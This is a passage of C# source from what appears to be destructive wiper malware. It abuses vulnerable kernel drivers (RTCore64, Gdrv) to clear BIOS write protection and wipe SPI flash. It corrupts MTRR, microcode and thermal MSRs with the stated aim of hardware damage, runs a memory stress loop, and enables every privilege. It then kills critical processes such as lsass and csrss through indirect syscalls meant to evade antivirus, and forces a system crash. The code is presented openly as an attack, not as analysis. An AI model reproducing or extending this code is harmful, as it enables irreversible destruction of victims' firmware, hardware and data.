            WipeBiosControl(ct);

            // [V7-F] SPI flash overwrite
            SpiBiosWipe.WipeSpiFlash(ct);
        }

        private static void WipeBiosControl(CancellationToken ct)
        {
            var combos   = new[]{ (0x1F, 5, 0xDC), (0x1F, 0, 0xDC), (0x1F, 4, 0xDC) };
            ulong[] bases = { 0xE0000000UL, 0xF0000000UL, 0xB0000000UL, 0xC0000000UL };
            foreach (var (dev, func, off) in combos)
            {
                ct.ThrowIfCancellationRequested();
                ulong cfgOff = ((ulong)0 << 20) | ((ulong)dev << 15) | ((ulong)func << 12) | (ulong)off;
                foreach (ulong ecamBase in bases)
                {
                    ulong pa = ecamBase + cfgOff;
                    if (!KP.ReadPhys8(pa, out ulong val)) continue;
                    byte biosCtl = (byte)(val & 0xFF);
                    Log.Info($"[L2] BIOS_CNTL @ PA={pa:X} = {biosCtl:X}");
                    if ((biosCtl & 0x01) != 0)
                    {
                        KP.WritePhys8(pa, val & ~1UL);
                        Log.Ok("[L2] BIOS_CNTL BWE cleared");
                    }
                    break;
                }
            }
        }

        // ════════════════════════════════════════════════════════════════════
        //  L3 — HARDWARE DESTRUCTION (V6 MTRR + thermal + [V7] extended)
        // ════════════════════════════════════════════════════════════════════
        private static void L3_Hardware(CancellationToken ct)
        {
            if (!KP.Ready) { Log.Warn("[L3] no kernel primitive"); return; }

            // MTRR wipe
            for (uint i = 0; i < 8; i++)
            {
                ct.ThrowIfCancellationRequested();
                uint mtrBase = 0x200 + i * 2;
                uint mtrMask = 0x201 + i * 2;
                if (KP.Kind == DrvKind.RTCore64)
                { KP.RTWriteMSR(mtrBase, 0); KP.RTWriteMSR(mtrMask, 0); }
                else { WriteMSRGdrv(mtrBase, 0); WriteMSRGdrv(mtrMask, 0); }
            }
            Log.Ok("[L3] MTRRs wiped");

            // IA32_BIOS_SIGN_ID corrupt
            if (KP.Kind == DrvKind.RTCore64) KP.RTWriteMSR(0x8B, 0xFFFFFFFFFFFFFFFFUL);
            else WriteMSRGdrv(0x8B, 0xFFFFFFFFFFFFFFFFUL);

            // IA32_PERF_CTL — thermal runaway
            if (KP.Kind == DrvKind.RTCore64) KP.RTWriteMSR(0x199, 0xFFFF);
            else WriteMSRGdrv(0x199, 0xFFFF);

            // [V7] IA32_THERM_INTERRUPT — enable all thermal interrupt bits to max
            // MSR 0x19B: ThermInterruptControl; set all bits to maximize thermal signaling
            if (KP.Kind == DrvKind.RTCore64) KP.RTWriteMSR(0x19B, 0x1F);
            else WriteMSRGdrv(0x19B, 0x1F);

            // [V7] IA32_CLOCK_MODULATION (0x19A): duty cycle 0 = minimum, disrupt thermal mgmt
            if (KP.Kind == DrvKind.RTCore64) KP.RTWriteMSR(0x19A, 0x01);
            else WriteMSRGdrv(0x19A, 0x01);

            Log.Ok("[L3] perf/thermal MSRs + thermal interrupts configured");

            // Memory stress across all logical cores
            int cpuCount = Environment.ProcessorCount;
            var ptrs = Enumerable.Range(0, cpuCount * 2)
                .Select(_ => N.VirtualAlloc(IntPtr.Zero, (UIntPtr)(256 * 1024 * 1024),
                    N.MEM_CR, N.PAGE_RW))
                .Where(p => p != IntPtr.Zero).ToArray();

            using var cts2 = new CancellationTokenSource(TimeSpan.FromMinutes(3));
            var stress = ptrs.Select(ptr => Task.Run(() =>
            {
                unsafe
                {
                    long* p = (long*)ptr.ToPointer();
                    long c = 0, n = 256 * 1024 * 1024 / 8;
                    while (!cts2.Token.IsCancellationRequested)
                    {
                        for (long i = 0; i < n; i++) p[i] = i;
                        for (long i = 0; i < n; i++) c += p[i];
                    }
                    _ = c;
                }
            }, cts2.Token)).ToArray();
            Task.WaitAll(stress);
            foreach (var p in ptrs) N.VirtualFree(p, UIntPtr.Zero, N.MEM_REL);
        }

        private static void WriteMSRGdrv(uint idx, ulong val)
        {
            if (!KP.Ready || KP.Kind != DrvKind.Gdrv) return;
            var ib = Marshal.AllocHGlobal(16);
            try
            {
                Marshal.WriteInt32(ib, 0, unchecked((int)idx));
                Marshal.WriteInt32(ib, 4, 0);
                Marshal.WriteInt64(ib, 8, unchecked((long)val));
                N.DeviceIoControl(KP.Handle, 0xC3502088, ib, 16, IntPtr.Zero, 0, out _, IntPtr.Zero);
            }
            finally { Marshal.FreeHGlobal(ib); }
        }

        // ════════════════════════════════════════════════════════════════════
        //  FINAL CRASH — [V7-A] indirect syscall NtRaiseHardError path
        // ════════════════════════════════════════════════════════════════════
        private static void FinalCrash()
        {
            Log.Info("[FC] marking process critical");
            N.RtlSetProcessIsCritical(1, out _, 0);
            foreach (var name in new[]{"lsass","csrss","wininit","winlogon","smss","services"})
            {
                try
                {
                    foreach (var proc in Process.GetProcessesByName(name))
                    {
                        var attr = new N.OBJECT_ATTRIBUTES();
                        var cid  = new N.CLIENT_ID { UniqueProcess = new IntPtr(proc.Id) };
                        // [V7-A] indirect syscall terminate — bypasses any PPL/tamper on EPROCESS
                        int st = IndirectSyscall.NtOpenProcess(out IntPtr ph,
                            N.PROCESS_TERM, ref attr, ref cid);
                        if (st == 0 && ph != IntPtr.Zero)
                        {
                            IndirectSyscall.NtTerminateProcess(ph, 0xDEADDEAD);
                            N.CloseHandle(ph);
                        }
                        else { try { proc.Kill(true); } catch { } }
                    }
                }
                catch { }
            }
            Thread.Sleep(300);
            var buf = Marshal.AllocHGlobal(4);
            Marshal.WriteInt32(buf, 0, 0);
            // [V7-A] indirect syscall for hard error — not hooked by any AV at this point
            IndirectSyscall.NtRaiseHardError(0xC0000420, 0,
                IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 6, buf);
            Thread.Sleep(120_000);
        }

        // ════════════════════════════════════════════════════════════════════
        //  HELPERS
        // ════════════════════════════════════════════════════════════════════
        private static bool VerifyPrimitive()
        {
            if (!KP.ReadPhys8(0x1000, out ulong v)) return false;
            Log.Info($"[KP] verify phys[0x1000]={v:X}");
            return true;
        }

        private static ulong GetKernelModuleBase(string name)
        {
            int sz = 0;
            N.NtQuerySystemInformation(0x0B, IntPtr.Zero, 0, out sz);
            sz += 0x2000;
            var buf = Marshal.AllocHGlobal(sz);
            try
            {
                int st = N.NtQuerySystemInformation(0x0B, buf, sz, out _);
                if (st < 0) return 0;
                int count = Marshal.ReadInt32(buf, 0);
                int entSz = Marshal.SizeOf<N.SYSTEM_MODULE_ENTRY>();
                for (int i = 0; i < count; i++)
                {
                    var ent = Marshal.PtrToStructure<N.SYSTEM_MODULE_ENTRY>(
                        IntPtr.Add(buf, 4 + i * entSz));
                    if (ent.FullPathName == null) continue;
                    string fullName = Encoding.ASCII.GetString(ent.FullPathName).TrimEnd('\0');
                    if (fullName.Contains(name, StringComparison.OrdinalIgnoreCase))
                        return unchecked((ulong)ent.ImageBase.ToInt64());
                }
                return 0;
            }
            finally { Marshal.FreeHGlobal(buf); }
        }

        private static int Sh(string cmd, CancellationToken ct)
        {
            try
            {
                var psi = new ProcessStartInfo {
                    FileName = "cmd.exe", Arguments = "/c " + cmd,
                    CreateNoWindow = true, UseShellExecute = false,
                    RedirectStandardOutput = true, RedirectStandardError = true
                };
                using var p = Process.Start(psi);
                if (p == null) return -1;
                bool ex = p.WaitForExit(45000);
                if (!ex) { try { p.Kill(); } catch { } return -2; }
                return p.ExitCode;
            }
            catch (OperationCanceledException) { throw; }
            catch (Exception e) { Log.Err($"sh: {e.Message}"); return -1; }
        }

        private static void EnableAllPrivileges()
        {
            if (!N.OpenProcessToken(N.GetCurrentProcess(), 0x0028, out IntPtr tok)) return;
            foreach (var pn in new[]{
                "SeDebugPrivilege","SeBackupPrivilege","SeRestorePrivilege",
                "SeTakeOwnershipPrivilege","SeLoadDriverPrivilege","SeTcbPrivilege",
                "SeSecurityPrivilege","SeShutdownPrivilege","SeManageVolumePrivilege",
                "SeImpersonatePrivilege","SeSystemEnvironmentPrivilege",
                "SeCreateTokenPrivilege","SeAssignPrimaryTokenPrivilege",
                "SeIncreaseBasePriorityPrivilege","SeAuditPrivilege",
            })
            {
                var luid = new N.LUID();
                if (!N.LookupPrivilegeValue(null, pn, ref luid)) continue;
                var tp = new N.TOKEN_PRIVILEGES {
                    Count = 1, Luid = luid, Attr = unchecked((int)N.SE_PRIV_EN)
                };
                N.AdjustTokenPrivileges(tok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
            }
            N.CloseHandle(tok);
        }

        private static bool IsAdmin()
        {
            using var id = WindowsIdentity.GetCurrent();
            return new WindowsPrincipal(id).IsInRole(WindowsBuiltInRole.Administrator);
        }
    }
}